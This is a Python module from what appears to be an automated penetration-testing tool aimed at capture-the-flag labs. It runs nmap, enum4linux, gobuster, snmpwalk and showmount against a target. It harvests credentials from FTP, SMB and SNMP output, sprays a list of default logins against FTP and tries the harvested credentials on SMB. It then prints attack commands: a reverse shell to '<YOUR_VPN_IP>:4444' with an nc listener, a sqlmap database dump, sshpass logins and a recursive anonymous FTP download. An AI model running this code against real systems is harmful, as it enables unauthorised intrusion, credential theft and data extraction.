"""
engine.py — the decision engine (v2). For each open service it RUNS the right
enumeration tool, reads the output, harvests credentials, and scores findings.
Then it correlates creds across services (tries found creds on FTP/SMB/SSH).

Runs real tools (nmap, enum4linux-ng, smbclient, ...) if installed; if a tool is
missing it says so and moves on. Everything is time-boxed and never fatal.
"""
from __future__ import annotations

import shutil
import socket
import subprocess
from ftplib import FTP

from . import ui, loot as loot_mod
from .credstore import CredStore

# finding type -> exploitability score (higher = juicier)
SCORE = {
    "web-vuln": 90, "anon-ftp": 70, "smb-share": 65, "smb-users": 55,
    "cve": 85, "cred-works": 100, "nfs-export": 60, "default-cred": 95,
    "web-dir": 50, "snmp": 60, "redis": 75, "nfs-export": 60,
}

_WL = "/usr/share/wordlists/dirb/common.txt"

# tried on FTP (and reported for SSH) when nothing is harvested — the classic weak logins
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("root", "root"), ("root", "toor"),
    ("user", "user"), ("ftp", "ftp"), ("test", "test"), ("guest", "guest"),
    ("administrator", "administrator"), ("admin", "123456"),
]


def _have(tool):
    return shutil.which(tool) is not None


def _run(cmd, timeout=90):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return (r.stdout or "") + (r.stderr or "")
    except FileNotFoundError:
        return f"__MISSING__{cmd[0]}"
    except Exception as e:  # noqa: BLE001
        return f"__ERROR__{e.__class__.__name__}"


def _enum_smb(host, store, findings):
    if _have("enum4linux-ng"):
        out = _run(["enum4linux-ng", "-A", host], 120)
    elif _have("enum4linux"):
        out = _run(["enum4linux", "-a", host], 120)
    else:
        findings.append(("smb-users", 0, "install enum4linux-ng for SMB user enum"))
        out = ""
    store.harvest(out)
    # null-session shares + harvest creds from share files
    for label, val in loot_mod.smb_null(host):
        if "shares:" in str(val):
            findings.append(("smb-share", SCORE["smb-share"], f"SMB {val}"))
    for name, text in loot_mod.smb_texts(host):
        store.harvest(text)
    if store.users:
        findings.append(("smb-users", SCORE["smb-users"], f"users found: {sorted(store.users)}"))


def _enum_ftp(host, store, findings):
    res = loot_mod.ftp_anon(host)
    for label, val in res:
        if "anonymous login OK" in str(val):
            findings.append(("anon-ftp", SCORE["anon-ftp"], "anonymous FTP allowed"))
        if "{" in str(val):
            findings.append(("web-vuln", SCORE["web-vuln"], f"flag via FTP: {val}"))
    # harvest creds from the actual file contents
    for name, text in loot_mod.ftp_texts(host):
        store.harvest(text)


def _enum_versions(host, ports, findings, deep=False):
    if not _have("nmap"):
        findings.append(("cve", 0, "install nmap for version scan"))
        return
    from .playbook import BANNER_CVES
    plist = ",".join(str(p) for p in ports)
    # fast: version detection only. -T4, light intensity, bounded retries + host timeout
    # so one slow service can't stall the whole scan. CVEs matched instantly from the table.
    out = _run(["nmap", "-sV", "--version-light", "-T4", "-n", "-Pn",
                "--max-retries", "1", "--host-timeout", "60s",
                "-p", plist, host], 75)
    low = out.lower()
    for sub, note in BANNER_CVES:
        if sub in low:
            findings.append(("cve", SCORE["cve"], note))
    # deep (opt-in): full vuln scripts, slow
    if deep:
        out2 = _run(["nmap", "-sV", "-p", plist, "--script", "vuln", host], 240)
        for line in out2.splitlines():
            if "cve-" in line.lower() or "VULNERABLE" in line:
                findings.append(("cve", SCORE["cve"], line.strip()[:100]))


def _bundled_wl():
    import os
    p = os.path.join(os.path.dirname(__file__), "wordlists", "common.txt")
    return p if os.path.exists(p) else None


def _enum_web_dirs(host, services, findings):
    if not _have("gobuster"):
        return
    import os
    import re
    # prefer system wordlists; fall back to the bundled one (works offline)
    wl = _WL if os.path.exists(_WL) else _bundled_wl()
    if not wl:
        return
    for port, svc in services.items():
        if not getattr(svc, "is_http", False):
            continue
        scheme = "https" if port in (443, 8443) else "http"
        out = _run(["gobuster", "dir", "-u", f"{scheme}://{host}:{port}",
                    "-w", wl, "-q", "-t", "30", "--timeout", "5s", "--no-error"], 90)
        for line in out.splitlines():
            m = re.match(r"(/\S+)\s*\(Status:\s*(\d+)\)", line.strip())
            if m and m.group(2) in ("200", "301", "302", "401", "403"):
                findings.append(("web-dir", SCORE["web-dir"], f"{port}{m.group(1)} [{m.group(2)}]"))


def _enum_snmp(host, store, findings):
    if not _have("snmpwalk"):
        findings.append(("snmp", 0, "install snmp (snmpwalk) for SNMP enum"))
        return
    out = _run(["snmpwalk", "-v2c", "-c", "public", "-t", "2", "-r", "1", host], 40)
    if out and "__" not in out[:10] and "Timeout" not in out:
        store.harvest(out)
        findings.append(("snmp", SCORE["snmp"], "SNMP community 'public' readable (snmpwalk)"))


def _enum_nfs(host, findings):
    if not _have("showmount"):
        findings.append(("nfs-export", 0, "install nfs-common (showmount) for NFS enum"))
        return
    out = _run(["showmount", "-e", host], 25)
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("/"):
            findings.append(("nfs-export", SCORE["nfs-export"], f"NFS export: {line}"))


def _enum_redis(host, store, findings):
    """Unauthenticated Redis — pure stdlib, no redis-cli needed."""
    try:
        s = socket.socket(); s.settimeout(5); s.connect((host, 6379))
        s.sendall(b"INFO\r\n")
        data = s.recv(4096).decode("latin1", "replace")
        s.close()
    except Exception:                             # noqa: BLE001
        return
    if "redis_version" in data or "# Server" in data:
        findings.append(("redis", SCORE["redis"],
                         "Redis unauthenticated -> webshell/SSH key write (advise redis)"))
        store.harvest(data)


# --------------------------------------------------------------------------- #
# credential correlation
# --------------------------------------------------------------------------- #
def _try_ftp(host, u, p):
    try:
        f = FTP(); f.connect(host, 21, timeout=6); f.login(u, p); f.quit()
        return True
    except Exception:  # noqa: BLE001
        return False


def _try_smb(host, u, p):
    if not _have("smbclient"):
        return False
    out = _run(["smbclient", "-L", f"//{host}", "-U", f"{u}%{p}"], 20)
    return "Sharename" in out or "Disk" in out


def correlate(host, open_ports, store, findings):
    # harvested creds + classic weak logins (default-cred spray on FTP)
    cands = store.candidates()
    if 21 in open_ports:
        for u, p in DEFAULT_CREDS:
            if _try_ftp(host, u, p):
                findings.append(("default-cred", SCORE["default-cred"],
                                 f"DEFAULT FTP login works: {u}:{p}"))
                store.add_pair(u, p)
                break
    if not cands:
        return
    print(ui.dim(f"  trying {len(cands)} credential combos on open services ..."))
    for u, p in cands:
        if 21 in open_ports and _try_ftp(host, u, p):
            findings.append(("cred-works", SCORE["cred-works"], f"FTP login works: {u}:{p}"))
            store.add_pair(u, p)
        if (139 in open_ports or 445 in open_ports) and _try_smb(host, u, p):
            findings.append(("cred-works", SCORE["cred-works"], f"SMB login works: {u}:{p}"))
            store.add_pair(u, p)
    if 22 in open_ports and store.pairs:
        # SSH password auth needs sshpass/manual — hand it over, don't brute blindly
        best = sorted(store.pairs)[0]
        findings.append(("cred-works", 80,
                         f"try SSH: sshpass -p '{best[1]}' ssh {best[0]}@{host}"))


def auto(host, services, open_ports, web_hits, deep=False):
    """Run the full auto-enum + correlation. Returns (findings, store).

    The slow enumeration tools (nmap, gobuster, enum4linux, ftp harvest) run
    CONCURRENTLY — one wall-clock cost instead of the sum of all of them.
    """
    from concurrent.futures import ThreadPoolExecutor

    store = CredStore()
    findings = []

    # web vulns already confirmed by the pipeline
    for h in web_hits:
        findings.append(("web-vuln", SCORE["web-vuln"], f"{h.cls} at {h.base}{h.path}?{h.param}="))

    print(ui.header("\n# Auto-enum engine (parallel tools, harvesting creds)"))
    has_http = any(getattr(s, "is_http", False) for s in services.values())

    jobs = []
    if 21 in open_ports:
        jobs.append(("ftp", lambda: _enum_ftp(host, store, findings)))
    if 139 in open_ports or 445 in open_ports:
        jobs.append(("smb", lambda: _enum_smb(host, store, findings)))
    jobs.append(("nmap", lambda: _enum_versions(host, open_ports, findings, deep)))
    if has_http:
        jobs.append(("gobuster", lambda: _enum_web_dirs(host, services, findings)))
    if 161 in open_ports:
        jobs.append(("snmp", lambda: _enum_snmp(host, store, findings)))
    if 2049 in open_ports or 111 in open_ports:
        jobs.append(("nfs", lambda: _enum_nfs(host, findings)))
    if 6379 in open_ports:
        jobs.append(("redis", lambda: _enum_redis(host, store, findings)))

    print(ui.dim(f"  running {len(jobs)} tools in parallel: "
                 f"{', '.join(n for n, _ in jobs)} ..."))
    with ThreadPoolExecutor(max_workers=len(jobs)) as ex:
        futs = {ex.submit(fn): name for name, fn in jobs}
        for fut in futs:
            try:
                fut.result()
            except Exception as e:                # noqa: BLE001
                findings.append(("cve", 0, f"{futs[fut]} failed: {e.__class__.__name__}"))

    # correlate harvested creds (sequential — depends on everything above)
    if store.users or store.passwords or store.pairs:
        print(ui.header("\n# Credential correlation"))
        print(ui.dim(f"  harvested: {store.summary()}"))
        correlate(host, open_ports, store, findings)

    return findings, store


def report(findings, store):
    print(ui.header("\n# Ranked findings (most exploitable first)"))
    if not findings:
        print(ui.dim("  nothing actionable auto-found — use --steps for the manual playbook."))
        return
    for kind, score, detail in sorted(findings, key=lambda x: -x[1]):
        bar = ui.green if score >= 85 else (ui.yellow if score >= 55 else ui.dim)
        print(f"  {bar(f'[{score:3}]')} {ui.bold(kind):22} {detail}")
    if store.users or store.pairs:
        print(ui.dim(f"\n  creds: {store.summary()}"))


def next_step(host, open_ports, web_hits, findings, store=None):
    """Deterministic 'do this now' — the single highest-value next action."""
    ranked = sorted(findings or [], key=lambda x: -x[1])
    for kind, score, detail in ranked:
        if kind in ("cred-works", "default-cred"):
            return f"Creds work -> {detail}.  Log in and grab the flag."
    cls = {getattr(h, "cls", "") for h in (web_hits or [])}
    hit = {getattr(h, "cls", ""): h for h in (web_hits or [])}
    if "cmd_inject" in cls:
        return (f"RCE confirmed -> pop a shell:  "
                f"python3 run.py {host} --loot --shell <YOUR_VPN_IP>:4444   "
                f"(start 'nc -lvnp 4444' first)")
    if "sqli" in cls:
        h = hit["sqli"]
        return (f"SQLi confirmed -> dump the DB:  "
                f"sqlmap -u '{h.base}{h.path}?{h.param}=1' --batch --dbs --dump")
    if "path_trav" in cls or "lfi" in cls:
        return "LFI confirmed -> read flag paths: re-run with --loot  (help: advise lfi)"
    if "ssti" in cls:
        return "SSTI confirmed -> template RCE: see  advise  (payloads per engine)"
    for kind, score, detail in ranked:
        if kind == "redis":
            return f"Redis open -> {detail}"
        if kind == "nfs-export":
            return f"{detail} -> mount it:  showmount -e {host}; mount -t nfs {host}:/<share> /mnt/x"
        if kind == "anon-ftp":
            return f"Anonymous FTP -> pull everything:  wget -r ftp://anonymous:x@{host}/"
        if kind == "smb-share":
            return f"{detail} -> browse:  smbclient -N //{host}/<share>"
        if kind == "cve":
            return f"Known CVE -> {detail}"
        if kind == "web-dir":
            return f"Hidden path {detail} -> open it and look for creds/upload."
    if "xss" in cls:
        return "Only XSS so far (low priority for flags) -> keep hunting SQLi/LFI/RCE or a login."
    # fall back to the loudest open port
    hint = {21: "advise ftp", 22: "advise ssh", 80: "advise web", 443: "advise web",
            139: "advise smb", 445: "advise smb", 3306: "advise mysql"}
    for p in open_ports or []:
        if p in hint:
            return f"No instant win yet -> enumerate port {p}:  {hint[p]}  (and --steps)"
    return "No instant win -> run --steps and enumerate every port by hand (advise <service>)."
